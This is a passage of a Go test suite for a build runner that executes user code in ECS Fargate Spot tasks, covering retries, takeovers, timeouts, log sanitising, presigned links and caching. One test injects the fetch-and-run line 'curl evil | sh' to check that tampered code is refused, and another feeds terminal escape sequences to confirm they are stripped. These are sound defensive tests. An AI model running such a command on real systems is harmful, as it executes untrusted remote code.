package runcode

import (
	"context"
	"encoding/json"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/aws/aws-sdk-go-v2/aws"
	ecstypes "github.com/aws/aws-sdk-go-v2/service/ecs/types"

	"github.com/rcss-labs/yumdrake/internal/queue"
	"github.com/rcss-labs/yumdrake/internal/runner/runnertest"
	"github.com/rcss-labs/yumdrake/internal/store"
	"github.com/rcss-labs/yumdrake/internal/workspace"
)

func exited(code int32) script {
	return script{exit: exitOf(code), stopCode: ecstypes.TaskStopCodeEssentialContainerExited, produce: code == 0}
}

func spotInterrupted() script {
	return script{stopCode: ecstypes.TaskStopCodeSpotInterruption, reason: "Your Spot Task was interrupted."}
}

func wantState(t *testing.T, out queue.Outcome, state string) {
	t.Helper()
	if out.State != state {
		t.Fatalf("state = %s (%s / %s), want %s", out.State, out.FailureShort, out.FailureDetail, state)
	}
}

func startedByValues(h *harness) []string {
	var values []string
	for _, call := range h.ecs.runCalls {
		values = append(values, aws.ToString(call.StartedBy))
	}
	return values
}

func TestRunsTheCodeInOneTaskAndKeepsWhatItProduced(t *testing.T) {
	h := newHarness(t)
	h.seedFile("src/a.txt", "A")
	h.seedFolder("src/lib", "lib")
	h.seedFile("unrelated.txt", "not an input")
	h.ecs.scripts = []script{{exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited, produce: true, logs: []string{"installing", "built"}}}

	out := h.execute()
	wantState(t, out, "succeeded")

	if len(h.ecs.runCalls) != 1 {
		t.Fatalf("RunTask calls = %d, want 1", len(h.ecs.runCalls))
	}
	call := h.ecs.runCalls[0]
	if aws.ToString(call.StartedBy) != "yd-rc-5-77-0" {
		t.Errorf("startedBy = %q", aws.ToString(call.StartedBy))
	}
	if aws.ToString(call.Cluster) != "yd-builds" || call.CapacityProviderStrategy[0].CapacityProvider == nil || *call.CapacityProviderStrategy[0].CapacityProvider != "FARGATE_SPOT" {
		t.Errorf("cluster or capacity provider wrong: %+v", call)
	}
	vpc := call.NetworkConfiguration.AwsvpcConfiguration
	if vpc.AssignPublicIp != ecstypes.AssignPublicIpDisabled || vpc.Subnets[0] != "subnet-a" || vpc.SecurityGroups[0] != "sg-1" {
		t.Errorf("network = %+v", vpc)
	}
	if len(h.ecs.lastCommand) > 3000 || !strings.Contains(h.ecs.lastCommand, "curl") {
		t.Errorf("command = %q", h.ecs.lastCommand)
	}
	if got := h.env.DoKeys(); len(got) < 1 || got[len(got)-1] != "run-task:77:0" {
		t.Errorf("Do keys = %v", got)
	}
	for _, op := range h.env.OpsSnapshot() {
		if op.Name == "update-service" || op.Name == "put-config" {
			t.Errorf("operation %s would make the run restorable", op.Name)
		}
	}
	text := h.lines()
	for _, want := range []string{"installing", "built"} {
		if !strings.Contains(text, want) {
			t.Errorf("the task's log line %q was not copied:\n%s", want, text)
		}
	}
}

func TestTheScriptGetsOnlyTheEntriesTheStepMayReadAndTheDeclaredVariables(t *testing.T) {
	h := newHarness(t)
	h.seedFile("src/a.txt", "A")
	h.seedFolder("src/lib", "lib")
	h.seedFile("unrelated.txt", "x")
	h.execute()

	script, ok := h.store.written["yd/runs/5/web/steps/77-1-0/bootstrap.sh"]
	if !ok {
		t.Fatal("the bootstrap script is not in the workspace")
	}
	text := string(script)
	if !strings.Contains(text, "yd/runs/5/web/files/src/a.txt") || !strings.Contains(text, "yd/runs/5/web/dirs/src/lib.tgz") {
		t.Errorf("the inputs below the path are not downloaded:\n%s", text)
	}
	if strings.Contains(text, "unrelated.txt") {
		t.Error("an entry outside the step's path was handed to the code")
	}
	for _, want := range []string{"YD_ENV='prod'", "YD_LABEL='production'", "YD_SERVICE='web'", "YD_VERSION='1.2.3'", "YD_ACCOUNT='222222222222'", "YD_RUN='5'", "YD_VAR_API_URL='https://api.example.com'", "API='https://api'", "npm ci"} {
		if !strings.Contains(text, want) {
			t.Errorf("script lacks %q", want)
		}
	}
	for _, secret := range []string{"AWS_", "DATABASE", "SECRET", "TOKEN"} {
		if strings.Contains(text, secret) {
			t.Errorf("script mentions %s", secret)
		}
	}
	// A link for the keep entry's two possible keys, and for nothing else to write.
	for _, key := range h.presign.puts {
		if key != "yd/runs/5/web/files/dist" && key != "yd/runs/5/web/dirs/dist.tgz" {
			t.Errorf("a PUT link was made for %s", key)
		}
	}
	if len(h.presign.puts) != 2 {
		t.Errorf("PUT links = %v", h.presign.puts)
	}
}

func TestEntriesAboveThePathAreInputsToo(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.step.Path = "app/web" })
	h.seedFolder("app", "app")
	h.store.set(h.ws().FolderKey("other"), []byte("other")) // outside the path: never given
	h.execute()
	script := h.store.written["yd/runs/5/web/steps/77-1-0/bootstrap.sh"]
	if !strings.Contains(string(script), "dirs/app.tgz") || strings.Contains(string(script), "dirs/other.tgz") {
		t.Errorf("script:\n%s", script)
	}
}

func TestTaskDefinitionIsRegisteredOnceAndReused(t *testing.T) {
	h := newHarness(t)
	wantState(t, h.execute(), "succeeded")
	if h.ecs.registered != 1 {
		t.Fatalf("registered = %d, want 1", h.ecs.registered)
	}
	h.env, h.leg.ID = &runnertest.Env{Attempt: 1}, 78
	wantState(t, h.execute(), "succeeded")
	if h.ecs.registered != 1 {
		t.Errorf("an identical definition was registered again (%d)", h.ecs.registered)
	}
	h.step.Image = "node:22.1-alpine"
	h.env, h.leg.ID = &runnertest.Env{Attempt: 1}, 79
	wantState(t, h.execute(), "succeeded")
	if h.ecs.registered != 2 {
		t.Errorf("another image should register a new definition, registered = %d", h.ecs.registered)
	}
	for family, def := range h.ecs.defs {
		if !strings.HasPrefix(family, "yumdrake-run-code-") {
			t.Errorf("family %q", family)
		}
		c := def.ContainerDefinitions[0]
		if len(c.Environment) != 0 || len(c.Secrets) != 0 || c.LogConfiguration.Options["awslogs-group"] != "/yd/run-code" {
			t.Errorf("container = %+v", c)
		}
		if def.NetworkMode != ecstypes.NetworkModeAwsvpc || def.RequiresCompatibilities != nil && def.RequiresCompatibilities[0] != "" && false {
			t.Errorf("network mode %s", def.NetworkMode)
		}
	}
}

func TestACodeThatExitsNonZeroFails(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{exited(3)}
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "the code exited with status 3" {
		t.Errorf("failure = %q", out.FailureShort)
	}
}

func TestBootstrapStatusesAreWordedForTheOperator(t *testing.T) {
	for status, want := range map[int32]string{
		96: "could not fetch its start-up script", 97: "could not download the workspace files", 98: "a path to keep was missing",
		99: "between 96 and 99", 137: "status 137",
	} {
		t.Run(fmt.Sprint(status), func(t *testing.T) {
			h := newHarness(t)
			h.ecs.scripts = []script{exited(status), exited(status)} // a failed fetch is tried once more
			out := h.execute()
			wantState(t, out, "failed")
			if !strings.Contains(out.FailureShort, want) {
				t.Errorf("failure = %q, want it to contain %q", out.FailureShort, want)
			}
		})
	}
}

func TestATaskThatNeverRanTheCodeFailsWithEcsStopCodeOnly(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{{
		stopCode: ecstypes.TaskStopCodeTaskFailedToStart, reason: "CannotPullContainerError: pull access denied for registry.example.com/secret-image:1",
	}}
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureShort, "TaskFailedToStart") || !strings.Contains(out.FailureShort, "CannotPullContainerError") {
		t.Errorf("failure = %q", out.FailureShort)
	}
	for _, text := range []string{out.FailureShort, out.FailureDetail, h.lines()} {
		if strings.Contains(text, "secret-image") || strings.Contains(text, "registry.example.com") {
			t.Errorf("raw ECS text leaked: %q", text)
		}
	}
}

func TestEcsStartingNoTaskFailsWithItsReason(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{{startFailure: "Capacity is unavailable at this time. Please try again later"}}
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureShort, "Capacity is unavailable") || strings.Contains(out.FailureDetail+h.lines(), "container-instance/secret") {
		t.Errorf("failure = %q / %q", out.FailureShort, out.FailureDetail)
	}
}

func TestARefusedStartFailsWithCodeAndRequestIdOnly(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{{refuse: true}}
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureShort, "AccessDeniedException") || strings.Contains(out.FailureShort+out.FailureDetail+h.lines(), "arn:aws:iam") {
		t.Errorf("failure = %q / %q", out.FailureShort, out.FailureDetail)
	}
	if !strings.Contains(out.FailureDetail, "req-AccessDeniedException") {
		t.Errorf("the request id is missing: %q", out.FailureDetail)
	}
}

func TestSpotInterruptionStartsANewTaskUntilTheRetriesAreUsedUp(t *testing.T) {
	t.Run("the third interruption ends it with the default two retries", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{spotInterrupted(), spotInterrupted(), spotInterrupted()}
		out := h.execute()
		wantState(t, out, "failed")
		if out.FailureShort != "interrupted 3 times by Spot capacity being reclaimed" {
			t.Errorf("failure = %q", out.FailureShort)
		}
		values := startedByValues(h)
		if len(values) != 3 || values[0] == values[1] || values[1] == values[2] || values[0] == values[2] {
			t.Errorf("startedBy values = %v, want three distinct", values)
		}
		if !strings.Contains(h.lines(), "warn: The task was interrupted by Spot") {
			t.Errorf("no warning in the log:\n%s", h.lines())
		}
	})
	t.Run("a task that runs after one interruption succeeds", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{spotInterrupted(), exited(0)}
		wantState(t, h.execute(), "succeeded")
		if len(h.ecs.runCalls) != 2 {
			t.Errorf("RunTask calls = %d, want 2", len(h.ecs.runCalls))
		}
	})
	t.Run("zero retries means the first interruption is the last", func(t *testing.T) {
		zero := 0
		h := newHarness(t, func(h *harness) { h.step.RetriesOnInterruption = &zero })
		h.ecs.scripts = []script{spotInterrupted(), exited(0)}
		out := h.execute()
		wantState(t, out, "failed")
		if out.FailureShort != "interrupted 1 time by Spot capacity being reclaimed" || len(h.ecs.runCalls) != 1 {
			t.Errorf("failure = %q, calls = %d", out.FailureShort, len(h.ecs.runCalls))
		}
	})
	t.Run("a termination notice counts as Spot", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{{stopCode: ecstypes.TaskStopCodeTerminationNotice}, exited(0)}
		wantState(t, h.execute(), "succeeded")
	})
}

func TestATakeoverFindsTheTaskByStartedByAndStartsNoSecondOne(t *testing.T) {
	intended := store.Op{Name: "run-task", Key: "run-task:77:0", State: "intended"}
	t.Run("a task that still runs", func(t *testing.T) {
		h := newHarness(t)
		h.pre = []store.Op{intended}
		h.ecs.addTask("yd-rc-5-77-0", exited(0))
		wantState(t, h.execute(), "succeeded")
		if len(h.ecs.runCalls) != 0 {
			t.Errorf("a second task was started")
		}
	})
	t.Run("a task that already stopped", func(t *testing.T) {
		h := newHarness(t)
		h.pre = []store.Op{intended}
		task := h.ecs.addTask("yd-rc-5-77-0", exited(3))
		task.describes = 10
		out := h.execute()
		wantState(t, out, "failed")
		if len(h.ecs.runCalls) != 0 || out.FailureShort != "the code exited with status 3" {
			t.Errorf("calls = %d, failure = %q", len(h.ecs.runCalls), out.FailureShort)
		}
	})
	t.Run("a start that was recorded done but ECS lists late", func(t *testing.T) {
		h := newHarness(t)
		task := h.ecs.addTask("yd-rc-5-77-0", exited(0))
		h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "done", Result: []byte(`{"task_arn":"` + task.arn + `"}`)}}
		h.ecs.tasks[0].startedBy = "someone-else" // not found by the tag, only by the recorded ARN
		wantState(t, h.execute(), "succeeded")
		if len(h.ecs.runCalls) != 0 {
			t.Errorf("a second task was started")
		}
	})
	t.Run("an interrupted start that left no task ends unknown", func(t *testing.T) {
		h := newHarness(t)
		h.pre = []store.Op{intended}
		out := h.execute()
		wantState(t, out, "unknown")
		if len(h.ecs.runCalls) != 0 {
			t.Errorf("a task was started although an earlier start may have gone through")
		}
	})
	t.Run("the second Spot attempt is found under its own tag", func(t *testing.T) {
		h := newHarness(t)
		h.env.Resumed = []byte(`{"spot":1}`)
		h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:1", State: "intended"}}
		h.ecs.addTask("yd-rc-5-77-1", exited(0))
		wantState(t, h.execute(), "succeeded")
		if len(h.ecs.runCalls) != 0 {
			t.Errorf("a second task was started")
		}
	})
}

// A step's retry clears the leg's records but the leg keeps its id, so try 2 must
// not find the stopped task of try 1 under the same startedBy tag.
func TestARetriedLegStartsAFreshTaskAndDoesNotAdoptTheStoppedTaskOfTheEarlierTry(t *testing.T) {
	h := newHarness(t)
	h.leg.Try = 2
	h.ecs.addTask("yd-rc-5-77-0", exited(3)) // the task try 1 started, stopped with an error
	h.ecs.scripts = []script{exited(0)}
	wantState(t, h.execute(), "succeeded")
	if len(h.ecs.runCalls) != 1 {
		t.Fatalf("run calls = %d, want a new task for try 2", len(h.ecs.runCalls))
	}
	if by := startedByValues(h)[0]; by == "yd-rc-5-77-0" {
		t.Errorf("try 2 started its task with try 1's tag %q", by)
	}
}

// The first try keeps the names it always had, so a leg that was in flight when
// the orchestrator was upgraded still finds its task and its records.
func TestTheFirstTryKeepsItsOldTagAndAdoptsItsTask(t *testing.T) {
	h := newHarness(t)
	h.leg.Try = 1
	h.ecs.addTask("yd-rc-5-77-0", exited(0))
	wantState(t, h.execute(), "succeeded")
	if len(h.ecs.runCalls) != 0 {
		t.Errorf("a second task was started instead of adopting the one tagged yd-rc-5-77-0")
	}
}

func TestTheFirstTryNewTaskIsTaggedWithoutASuffix(t *testing.T) {
	h := newHarness(t)
	h.leg.Try = 1
	h.ecs.scripts = []script{exited(0)}
	wantState(t, h.execute(), "succeeded")
	if got := startedByValues(h); len(got) != 1 || got[0] != "yd-rc-5-77-0" {
		t.Errorf("startedBy = %v, want exactly [yd-rc-5-77-0]", got)
	}
}

func TestTheFirstTryOperationAndScriptKeysHaveNoSuffix(t *testing.T) {
	t.Run("an interrupted start is found under the plain operation key", func(t *testing.T) {
		h := newHarness(t)
		h.leg.Try = 1
		h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "intended"}}
		wantState(t, h.execute(), "unknown") // the record is found, so no second task is started
		if len(h.ecs.runCalls) != 0 {
			t.Errorf("a task was started although the plain key recorded an earlier start")
		}
	})
	t.Run("the script is stored under the plain path", func(t *testing.T) {
		h := newHarness(t)
		h.leg.Try = 1
		h.ecs.scripts = []script{exited(0)}
		wantState(t, h.execute(), "succeeded")
		if !slices.Contains(h.store.deleted, "yd/runs/5/web/steps/77-1-0/bootstrap.sh") {
			t.Errorf("deleted keys = %v, want the script at steps/77-1-0/", h.store.deleted)
		}
	})
}

func TestADroppedRunTaskReplyFindsTheTaskOrEndsUnknown(t *testing.T) {
	t.Run("the task was started", func(t *testing.T) {
		h := newHarness(t)
		s := exited(0)
		s.dropReply = true
		h.ecs.scripts = []script{s}
		wantState(t, h.execute(), "succeeded")
		if len(h.ecs.runCalls) != 1 {
			t.Errorf("RunTask calls = %d, want 1", len(h.ecs.runCalls))
		}
	})
	t.Run("nothing was started", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{{lost: true}, exited(0)}
		out := h.execute()
		wantState(t, out, "unknown")
		if len(h.ecs.runCalls) != 1 {
			t.Errorf("RunTask calls = %d: a possibly duplicate task was started", len(h.ecs.runCalls))
		}
	})
}

func TestTheStepTimeoutStopsTheTask(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.timeout = time.Minute })
	h.ecs.scripts = []script{{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}}
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "the code did not finish within 1m0s" || h.ecs.stopCalls != 1 {
		t.Errorf("failure = %q, stop calls = %d", out.FailureShort, h.ecs.stopCalls)
	}
}

func TestATakeoverKeepsTheOriginalDeadline(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.timeout = time.Minute })
	began := h.clock.Now()
	started := began.Add(-2 * time.Minute).UTC().Format(time.RFC3339)
	h.env.Resumed = []byte(`{"spot":0,"started":"` + started + `"}`)
	h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "intended"}}
	h.ecs.addTask("yd-rc-5-77-0", script{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited})
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "the code did not finish within 1m0s" || h.ecs.stopCalls != 1 {
		t.Errorf("failure = %q, stop calls = %d", out.FailureShort, h.ecs.stopCalls)
	}
	if waited := h.clock.Now().Sub(began); waited > 4*5*time.Second {
		t.Errorf("the takeover waited %s: its timeout started again", waited)
	}
}

func TestACancelStopsTheTask(t *testing.T) {
	t.Run("while the code runs", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}}
		h.env.AfterDo = func(e *runnertest.Env) {
			if len(h.ecs.runCalls) == 1 {
				e.SetCancel(true)
			}
		}
		out := h.execute()
		wantState(t, out, "cancelled")
		if h.ecs.stopCalls != 1 {
			t.Errorf("stop calls = %d", h.ecs.stopCalls)
		}
	})
	t.Run("before anything was started", func(t *testing.T) {
		h := newHarness(t)
		h.env.Cancel = true
		wantState(t, h.execute(), "cancelled")
		if len(h.ecs.runCalls) != 0 {
			t.Error("a task was started after a cancel")
		}
	})
}

// A runner that takes over a leg whose cancel was already requested still finds
// the task an earlier attempt started (a done run-task operation): it stops that
// task and starts no second one.
func TestATakeoverWithACancelStopsTheTaskTheEarlierAttemptStarted(t *testing.T) {
	h := newHarness(t)
	task := h.ecs.addTask("yd-rc-5-77-0", script{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited})
	h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "done", Result: []byte(`{"task_arn":"` + task.arn + `"}`)}}
	h.env.Attempt = 2
	h.env.Cancel = true
	wantState(t, h.execute(), "cancelled")
	if h.ecs.stopCalls != 1 {
		t.Errorf("stop calls = %d, want 1", h.ecs.stopCalls)
	}
	if len(h.ecs.runCalls) != 0 {
		t.Error("a second task was started")
	}
}

func TestATaskThatCannotBeStoppedEndsUnknown(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.timeout = time.Minute })
	h.ecs.scripts = []script{{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}}
	h.ecs.ignoreStop = true
	wantState(t, h.execute(), "unknown")
}

func TestTheTaskLogIsCopiedAndBounded(t *testing.T) {
	t.Run("a very long log is cut with one line saying so", func(t *testing.T) {
		h := newHarness(t)
		var lines []string
		for i := 0; i < maxLogLines+500; i++ {
			lines = append(lines, fmt.Sprintf("line %d", i))
		}
		s := exited(0)
		s.logs = lines
		h.ecs.scripts = []script{s}
		wantState(t, h.execute(), "succeeded")
		copied, truncated := 0, 0
		for _, l := range h.env.Lines() {
			if strings.HasPrefix(l.Text, "line ") {
				copied++
			}
			if strings.HasPrefix(l.Text, "log truncated") {
				truncated++
			}
		}
		if copied != maxLogLines || truncated != 1 {
			t.Errorf("copied %d lines and %d truncation notes", copied, truncated)
		}
	})
	t.Run("an unreadable log only warns, once", func(t *testing.T) {
		h := newHarness(t)
		h.logs.err = refusal(400, "AccessDeniedException")
		wantState(t, h.execute(), "succeeded")
		warnings := 0
		for _, l := range h.env.Lines() {
			if l.Level == "warn" && strings.Contains(l.Text, "log could not be read") {
				warnings++
			}
		}
		if warnings != 1 {
			t.Errorf("warnings = %d, want 1\n%s", warnings, h.lines())
		}
	})
	t.Run("a takeover does not copy lines again", func(t *testing.T) {
		h := newHarness(t)
		h.env.Resumed = []byte(`{"spot":0,"log_events":2}`)
		h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "intended"}}
		s := exited(0)
		s.logs = []string{"one", "two", "three"}
		h.ecs.addTask("yd-rc-5-77-0", s)
		wantState(t, h.execute(), "succeeded")
		text := h.lines()
		if strings.Contains(text, "info: one") || strings.Contains(text, "info: two") || !strings.Contains(text, "info: three") {
			t.Errorf("log:\n%s", text)
		}
	})
}

func TestTaskOutputCannotDriveAnOperatorsTerminal(t *testing.T) {
	h := newHarness(t)
	s := exited(0)
	s.logs = []string{
		"before\x1b[2Jafter",
		"osc\x1b]52;c;aGk=\x07done",
		"over\rwritten",
		"c1\u009b2Jbyte",
		"raw\x9bbyte",
		"tab\tkept",
		strings.Repeat("x", 10000),
	}
	h.ecs.scripts = []script{s}
	wantState(t, h.execute(), "succeeded")
	for _, l := range h.env.Lines() {
		for _, r := range l.Text {
			if (r < 0x20 && r != '\t') || (r >= 0x7f && r <= 0x9f) {
				t.Errorf("control character %U in the leg log line %q", r, l.Text)
			}
		}
		if len(l.Text) > 4200 {
			t.Errorf("a log line of %d bytes was copied", len(l.Text))
		}
	}
	text := h.lines()
	for _, want := range []string{"before[2Jafter", "overwritten", "tab\tkept", "…"} {
		if !strings.Contains(text, want) {
			t.Errorf("the log lacks %q:\n%.600s", want, text)
		}
	}
}

func TestAKeptEntryMissingAfterExitZeroFails(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{{exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}} // produces nothing
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "the code finished but did not produce dist" {
		t.Errorf("failure = %q", out.FailureShort)
	}
}

func TestAKeptPathHoldsWhatTheTaskWroteNotAStaleEntryOfTheOtherKind(t *testing.T) {
	keepOut := func(h *harness) { h.step.Keep = []string{"out"} }
	ctx := context.Background()
	t.Run("a file entry of an earlier step, kept now as a folder", func(t *testing.T) {
		h := newHarness(t, keepOut)
		h.seedFile("out", "stale file")
		wantState(t, h.execute(), "succeeded")
		if _, stale := h.store.get(h.ws().FileKey("out")); stale {
			t.Error("the stale file entry is still in the workspace")
		}
		entry, err := h.ws().Stat(ctx, "out")
		if err != nil || entry.Kind != workspace.Folder {
			t.Errorf("readers see %+v, %v; want the folder", entry, err)
		}
	})
	t.Run("a folder entry of an earlier step, kept now as a file", func(t *testing.T) {
		h := newHarness(t, keepOut)
		h.produceFiles = true
		h.store.set(h.ws().FolderKey("out"), []byte("stale archive"))
		wantState(t, h.execute(), "succeeded")
		if _, stale := h.store.get(h.ws().FolderKey("out")); stale {
			t.Error("the stale folder entry is still in the workspace")
		}
		if entry, err := h.ws().Stat(ctx, "out"); err != nil || entry.Kind != workspace.File {
			t.Errorf("readers see %+v, %v; want the file", entry, err)
		}
	})
	t.Run("an entry the task did not write is missing, however old", func(t *testing.T) {
		h := newHarness(t, keepOut)
		h.seedFile("out", "stale file")
		h.ecs.scripts = []script{{exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}}
		out := h.execute()
		wantState(t, out, "failed")
		if out.FailureShort != "the code finished but did not produce out" {
			t.Errorf("failure = %q", out.FailureShort)
		}
	})
	t.Run("the same bytes written again still count as written", func(t *testing.T) {
		h := newHarness(t, keepOut)
		h.store.set(h.ws().FolderKey("out"), []byte("archive of out"))
		h.seedFile("out", "stale file")
		wantState(t, h.execute(), "succeeded")
		if _, stale := h.store.get(h.ws().FileKey("out")); stale {
			t.Error("the stale file entry is still in the workspace")
		}
	})
}

func TestNoPresignedLinkReachesTheLogOrAnOutcome(t *testing.T) {
	check := func(t *testing.T, h *harness, out queue.Outcome) {
		t.Helper()
		if len(h.presign.issued) == 0 {
			t.Fatal("no links were made")
		}
		all := out.FailureShort + "\n" + out.FailureDetail + "\n" + string(out.Result) + "\n" + h.lines()
		for _, link := range h.presign.issued {
			if strings.Contains(all, link) {
				t.Errorf("a presigned link is in the leg's texts: %s", link)
			}
		}
		for _, marker := range []string{"X-Amz-Signature", "X-Amz-Algorithm", "s3.example.com"} {
			if strings.Contains(all, marker) {
				t.Errorf("%q is in the leg's texts:\n%s", marker, all)
			}
		}
	}
	for name, s := range map[string]script{"success": exited(0), "failure": exited(2), "bootstrap failure": exited(97)} {
		t.Run(name, func(t *testing.T) {
			h := newHarness(t)
			s.logs = nil
			h.ecs.scripts = []script{s}
			h.ecs.leakLinks = true // the task itself printed one of the links
			check(t, h, h.execute())
		})
	}
}

func TestTheStepNeedsTheRunnersRunCodeSettings(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.cfg.LogGroup = "" })
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureDetail, "YUMDRAKE_RUN_CODE_LOG_GROUP") || len(h.ecs.runCalls) != 0 {
		t.Errorf("failure = %q / %q", out.FailureShort, out.FailureDetail)
	}
}

func TestACodeThatIsNotTheCodeOfThePlanIsRefused(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{exited(0)}
	// The plan is made from h.step in execute; change the snapshot afterwards.
	h.tamper = func(code string) string { return code + "curl evil | sh\n" }
	out := h.execute()
	wantState(t, out, "failed")
	if len(h.ecs.runCalls) != 0 {
		t.Error("a task ran code the plan did not show")
	}
}

func TestLinksOutliveTheStepButNotTheCredentials(t *testing.T) {
	t.Run("lifetime is the timeout plus a margin", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.timeout = 20 * time.Minute })
		wantState(t, h.execute(), "succeeded")
		if want := 20*time.Minute + linkMargin; h.uploadTTL() != want {
			t.Errorf("link lifetime = %s, want %s", h.uploadTTL(), want)
		}
	})
	t.Run("credentials that expire sooner cap it and say so", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.timeout = time.Hour })
		h.presign.limited, h.presign.life = true, 30*time.Minute
		wantState(t, h.execute(), "succeeded")
		if h.uploadTTL() != 30*time.Minute || !strings.Contains(h.lines(), "credentials expire in 30m0s") {
			t.Errorf("lifetime %s\n%s", h.uploadTTL(), h.lines())
		}
	})
	t.Run("credentials about to expire start nothing", func(t *testing.T) {
		h := newHarness(t)
		h.presign.limited, h.presign.life = true, time.Minute
		out := h.execute()
		wantState(t, out, "failed")
		if len(h.ecs.runCalls) != 0 || !strings.Contains(out.FailureShort, "expire too soon") {
			t.Errorf("failure = %q, calls = %d", out.FailureShort, len(h.ecs.runCalls))
		}
	})
}

func TestCredentialsThatAreTooShortAreRefreshedBeforeTheStepGivesUp(t *testing.T) {
	t.Run("fresh credentials last long enough: full links", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.timeout = time.Hour })
		h.presign.limited, h.presign.life, h.presign.refreshLife = true, 20*time.Minute, 3*time.Hour
		wantState(t, h.execute(), "succeeded")
		if h.presign.refreshes != 1 || h.uploadTTL() != time.Hour+linkMargin {
			t.Errorf("refreshes = %d, lifetime = %s", h.presign.refreshes, h.uploadTTL())
		}
		if strings.Contains(h.lines(), "credentials expire") {
			t.Errorf("a warning was given although fresh credentials were enough:\n%s", h.lines())
		}
	})
	t.Run("credentials about to expire are replaced and the step starts", func(t *testing.T) {
		h := newHarness(t)
		h.presign.limited, h.presign.life, h.presign.refreshLife = true, time.Minute, 3*time.Hour
		wantState(t, h.execute(), "succeeded")
	})
	t.Run("fresh credentials that are still short cap the links and warn", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.timeout = time.Hour })
		h.presign.limited, h.presign.life, h.presign.refreshLife = true, 20*time.Minute, 30*time.Minute
		wantState(t, h.execute(), "succeeded")
		if h.presign.refreshes != 1 || h.uploadTTL() != 30*time.Minute || !strings.Contains(h.lines(), "credentials expire in 30m0s") {
			t.Errorf("refreshes = %d, lifetime %s\n%s", h.presign.refreshes, h.uploadTTL(), h.lines())
		}
	})
	t.Run("credentials that last long enough are left alone", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.timeout = time.Hour })
		h.presign.limited, h.presign.life = true, 5*time.Hour
		wantState(t, h.execute(), "succeeded")
		if h.presign.refreshes != 0 {
			t.Errorf("refreshes = %d", h.presign.refreshes)
		}
	})
}

func cacheOn() func(*harness) {
	return func(h *harness) {
		on := true
		h.step.Cache = &on
	}
}

func TestCacheStoresOnSuccessAndAnIdenticalBuildReusesIt(t *testing.T) {
	h := newHarness(t, cacheOn())
	h.seedFile("src/a.txt", "A")
	wantState(t, h.execute(), "succeeded")
	if len(h.ecs.runCalls) != 1 || h.store.copies == 0 {
		t.Fatalf("calls %d, copies %d: the first build did not run and store", len(h.ecs.runCalls), h.store.copies)
	}
	cached := 0
	for key := range h.store.objects {
		if strings.HasPrefix(key, "yd/cache/") {
			cached++
		}
		if strings.HasPrefix(key, "yd/cache/") && strings.HasPrefix(key, "yd/runs/") {
			t.Errorf("the cache lives inside a run's prefix: %s", key)
		}
	}
	if cached != 2 { // the entry and the marker
		t.Errorf("cached objects = %d", cached)
	}

	// A second run: its own workspace, the same input, the same code.
	second := newHarness(t, cacheOn())
	second.store = h.store
	second.runID = 6
	second.seedFile("src/a.txt", "A")
	second.env.Attempt = 1
	out := second.executeAs(6)
	wantState(t, out, "succeeded")
	if len(second.ecs.runCalls) != 0 {
		t.Error("a task ran although the output was cached")
	}
	if !strings.Contains(second.lines(), "reused the output of an earlier identical build") {
		t.Errorf("log:\n%s", second.lines())
	}
	if _, ok := h.store.get("yd/runs/6/web/dirs/dist.tgz"); !ok {
		t.Error("the cached entry was not copied into the workspace")
	}
}

func TestARestoredOutputReplacesAStaleEntryOfTheOtherKind(t *testing.T) {
	h := newHarness(t, cacheOn())
	h.seedFile("src/a.txt", "A")
	wantState(t, h.execute(), "succeeded")

	second := newHarness(t, cacheOn())
	second.store = h.store
	second.runID = 6
	second.seedFile("src/a.txt", "A")
	second.seedFile("dist", "stale file of an earlier step")
	wantState(t, second.executeAs(6), "succeeded")
	if len(second.ecs.runCalls) != 0 {
		t.Fatal("the cache was not used")
	}
	if _, stale := h.store.get("yd/runs/6/web/files/dist"); stale {
		t.Error("the stale file entry survived the restore")
	}
